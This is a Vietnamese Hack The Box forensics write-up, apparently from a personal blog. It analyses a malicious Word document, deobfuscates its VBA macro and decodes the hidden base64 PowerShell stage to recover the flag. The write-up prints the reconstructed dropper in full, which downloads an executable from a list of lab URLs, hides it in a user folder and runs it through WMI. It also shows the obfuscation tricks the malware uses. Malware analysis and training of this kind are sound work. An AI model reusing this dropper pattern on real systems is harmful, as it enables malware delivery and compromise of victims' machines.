---
title: "emo"
description: "WearRansom ransomware just got loose in our company. The SOC has traced the initial access to a phishing attack, a Word document with macros. Take a look at..."
pubDate: 2026-04-05
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file doc tên `emo.doc`.
* **Description:** Ransomware WearRansom vừa bùng phát trong công ty của chúng tôi. Đội SOC đã lần ra điểm xâm nhập ban đầu là một chiến dịch phishing qua file Word có chứa macro. Hãy kiểm tra tài liệu này xem bạn có tìm thêm được thông tin gì về mã độc và cả flag không.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### EMO BOI
Đề cho ta một file doc, dùng `oletools` để phân tích nó.

Đầu tiên, mình chạy `oleid` để xem file này có gì bất thường:

![](/images/posts/emo/2026-03-29_10-14.png)

Như ta có thể thấy, phần VBA Macro cực kỳ đáng ngờ. Nên mình chạy tiếp `olevba` để xem attacker đã nhúng đoạn code VBA nào vào:

![](/images/posts/emo/2026-03-29_10-21.png)

Đoạn VBA macro bị obfuscate khá nặng, ta phân tích từ từ từng phần:
1. Macro VBA tự động chạy khi nạn nhân mở file doc ở chế độ `enable editing`.
2. Hàm `Function X4al3i4glox(Gav481k8nh28)` nhận một chuỗi làm đầu vào, sau đó xử lý chuỗi `][(s)]w` bằng hàm Replace.

Dừng ở đây một chút, lướt qua đoạn VBA độc hại, mình thấy một vài chuỗi chứa pattern đó:

```vb
E6qgao74pfq = "][(s" + ")]wro][(s)]w][(s)]wce][(s)]w" + "s][(s)]ws][(s)]w" + Xta0s1qhuxcif8qqi5
Op93rci3r56v3hsg = "][(s)]w][(s" + ")]w:][(s)]ww][(s)]win][(s)]w][(s)" + "]w3][(s)]w2][(s)]w_][(s)]w" + Jxjv2dzc048yq4alc6
K8dgvsqr6fhbct6v = "][(s)]w][(s)]ww" + "][(s)]wi][(s)]wnm][(s)]w][(s)]" + "wgm][(s)]wt][(s)]w][(s)]w" + Jeo_8i41vkli6

VBA FORM Variable "b'Fwder3b7t4tqrecw'" IN 'emo.doc' - OLE stream: 'Macros/Get4ipjzmjfvp'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
b'][(s)]wP][(s)]w'
-------------------------------------------------------------------------------
VBA FORM Variable "b'Mvskm12if9c843w3'" IN 'emo.doc' - OLE stream: 'Macros/Get4ipjzmjfvp'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
b'][(s)]wtar][(s)]w'
-------------------------------------------------------------------------------
VBA FORM Variable "b'Cn8r2cg8i626ztt'" IN 'emo.doc' - OLE stream: 'Macros/Get4ipjzmjfvp'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
b'][(s)]wtu][(s)]w'
```
Trông như có vài chữ cái nằm xen trong pattern ta vừa thấy, tuy nhiên mình không tìm thấy mấy biến được nối ở phía sau chuỗi, nên mình chỉ thử tách bỏ chuỗi `][(s)]w` ra và thu được:

```vb
E6qgao74pfq = rocess
Op93rci3r56v3hsg = :win32_
K8dgvsqr6fhbct6v = winmgmt
Get4ipjzmjfvp.Fwder3b7t4tqrecw = P
Get4ipjzmjfvp.Mvskm12if9c843w3 = tar
Get4ipjzmjfvp.Cn8r2cg8i626ztt = tu
```
Wow wow wow, trông rất sus, 99% là `winmgmt:win32_Process`, nên mình tìm toàn bộ các biến có chứa 3 chuỗi này:
```vb
Sd0hj_y8cq79n589qq = K8dgvsqr6fhbct6v + Jv2btd64ezie8rdyer + Op93rci3r56v3hsg + Get4ipjzmjfvp.Fwder3b7t4tqrecw + E6qgao74pfq
``` 
Đúng là `winmgmts:win32_Process`. Lần tiếp theo biến `Sd0hj_y8cq79n589qq`:

```vb
Amst4ijfvo1r0b5ium = I51m0kjl96lpdcfhm(Sd0hj_y8cq79n589qq)
' Search for Amst4ijfvo1r0b5ium:
Set Rom9dzby5v3unv8 = CreateObject(Amst4ijfvo1r0b5ium)
' Search for I51m0kjl96lpdcfhm:
Function I51m0kjl96lpdcfhm(St7625txnot)
Sxhaen2_r4b3crptm = Dw75ayd2hpcab6.X4al3i4glox(Swa7jh9qx56op58nf)
I51m0kjl96lpdcfhm = Sxhaen2_r4b3crptm
End Function
' If you do this, you should find the function I51m0kjl96lpdcfhm is longer since it obfuscated, however only these 2 lines contain something meaningful
```
Đoạn code này làm chính xác những gì ta vừa làm để decode chuỗi bị obfuscate, trong đó `X4al3i4glox` thay thế các chuỗi rác để lộ ra dữ liệu thật.

Mình bị kẹt ở đoạn này khá lâu để tìm một chuỗi khác mà mình tưởng đã bỏ sót, nhưng tìm mãi không thấy. Tuy nhiên mình để ý thấy dòng này xuất hiện rất sớm trong macro:

```vb
sss = Dw75ayd2hpcab6.StoryRanges.Item(1)
```

Sau khi tìm hiểu, mình biết dòng này cho thấy payload thật được viết ngay trong phần `main text` của file `.doc`, vì `Item(1)` tương ứng với hằng số `wdMainTextStory` trong Word. Bạn có thể đọc thêm về cơ chế này tại đây:

[Document.StoryRanges property (Word)](https://learn.microsoft.com/en-us/office/vba/api/word.document.storyranges)

[WdStoryType enumeration (Word)](https://learn.microsoft.com/en-us/office/vba/api/word.wdstorytype)

Vậy ta chạy `strings` trên file `emo.doc` để tìm payload thú vị này:

![](/images/posts/emo/2026-03-31_17-43.png)

Bạn có thể thấy cùng pattern `][(s)]w`, nhưng dài quá không copy bằng tay nổi nên mình dùng một script Python nhỏ để decode hộ:

```python
import base64
import re

def decode_payload(file_path):
    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        raw_data = f.read()

    # find the last noise index appears
    last_noise_idx = raw_data.rfind("(s)")
    if last_noise_idx != -1:
        raw_data = raw_data[:last_noise_idx + 30]
    clean_text = re.sub(r".{2}\(s\).w", "", raw_data)
    clean_text = clean_text.replace("\n", "").replace("\r", "").replace(" ", "")

    print(clean_text)

decode_payload("output.txt")
```

![](/images/posts/emo/2026-03-31_17-49.png)

Trông giống một chuỗi base64 đi kèm flag `-ENCOD`, nên mình nâng cấp đoạn code thêm mấy dòng sau trước khi in payload:

```python
# find base64 strings
    match = re.search(r"-ENCOD(.*)", clean_text, re.IGNORECASE)
    
    if match:
        raw_b64 = match.group(1)
        b64_real = raw_b64[::2] # skip alternating null bytes from UTF-16LE encoding
        
        pad_len = 4 - (len(b64_real) % 4)
        if pad_len != 4:
            b64_real += "=" * pad_len
        
        # decode
        try:
            decoded_bytes = base64.b64decode(b64_real)
            ps1_script = decoded_bytes.decode('utf-16le', errors='ignore')
            
            print("POWERSHELL SCRIPT:")
            print(ps1_script)
        except Exception as e:
            print(f"Error: {e}")
    else:
        print("-ENCOD flag not found.")
```

![](/images/posts/emo/2026-03-29_11-48.png)

Sau khi format lại, payload trông như sau:
```powershell
$Dir = [System.IO.Directory]
$NetService = [System.Net.ServicePointManager]

$HiddenDir = $HOME + '\Jrbevk4\Ccwr_2h'
$Dir::CreateDirectory($HiddenDir)

$NetService::SecurityProtocol = 'Tls12'
$FN5ggmsH = (182, 187, 229, 146, 231, 177, 151, 149, 166)
$FN5ggmsH += (186, 141, 228, 182, 177, 171, 229, 236, 239, 239, 239, 228, 181, 182, 171, 229, 234, 239, 239, 228)
$FN5ggmsH += (185, 179, 190, 184, 229, 151, 139, 157, 164, 235, 177, 239, 171, 183, 236, 141, 128, 187, 235, 134, 128, 158, 177, 176, 139)
$FN5ggmsH += (183, 154, 173, 128, 175, 151, 238, 140, 183, 162, 228, 170, 173, 179, 229)

$ExePath = $HiddenDir + '\Ale7g_8.exe'
$ConfPath = $HiddenDir + '\Ale7g_8.conf'

$WebClient = New-Object Net.WebClient
$UrlList = @(
    "http://da-industrial.htb/js/9IdLP/",
    "http://daprofesional.htb/data4/hWgWjTV/",
    "https://dagranitegiare.htb/wp-admin/tV/",
    "http://www.outspokenvisions.htb/wp-includes/aWoM/",
    "http://mobsouk.htb/wp-includes/UY30R/",
    "http://biglaughs.htb/smallpotatoes/Y/",
    "https://ngllogistics.htb/adminer/W3mkB/"
)

foreach ($url in $UrlList) {
    try {
        $WebClient.DownloadFile($url, $ExePath)

        if ((Get-Item $ExePath).Length -ge 45199) {    
            $url.ToCharArray() | ForEach-Object {
                $FN5ggmsH += ([byte][char]$_ -bxor 0xdf)
            }
            $FN5ggmsH += 228
            
            [Convert]::ToBase64String($FN5ggmsH) | Out-File $ConfPath
            ([wmiclass]'win32_Process').Create($ExePath)
                        break
        }
    } catch {}
}
```

Payload cố gắng tải một file `.exe` từ 7 URL khác nhau. Tuy nhiên hãy nhìn kỹ vào biến `$FN5ggmsH`:

Malware lấy URL đó, XOR từng ký tự với `0xdf` rồi nối vào mảng `$FN5ggmsH`. Cuối cùng, nó thêm `228` vào cuối, mã hóa Base64 toàn bộ mảng và lưu thành file config:

```powershell 
[Convert]::ToBase64String($FN5ggmsH) | Out-File $ConfPath
```


Điều này strongly recommend mảng số được gán sẵn trong `$FN5ggmsH` cũng đã bị XOR với cùng key đó. Ta thử kiểm chứng idea này:

```powershell
$FN5ggmsH = (182,187,229,146,231,177,151,149,166)
$FN5ggmsH += (186,141,228,182,177,171,229,236,239,239,239,228,181,182,171,229,234,239,239,228)
$FN5ggmsH += (185,179,190,184,229,151,139,157,164,235,177,239,171,183,236,141,128,187,235,134,128,158,177,176,139)
$FN5ggmsH += (183,154,173,128,175,151,238,140,183,162,228,170,173,179,229)

$decoded = ""
foreach ($number in $FN5ggmsH){
    $decoded += [char]($number -bxor 0xdf)
}
Write-Host "$decoded"
```

![](/images/posts/emo/2026-03-31_18-28.png)

## 3. Solution
1. **Kết quả:** Flag là `HTB{4n0th3R_d4Y_AnoThEr_pH1Sh}`
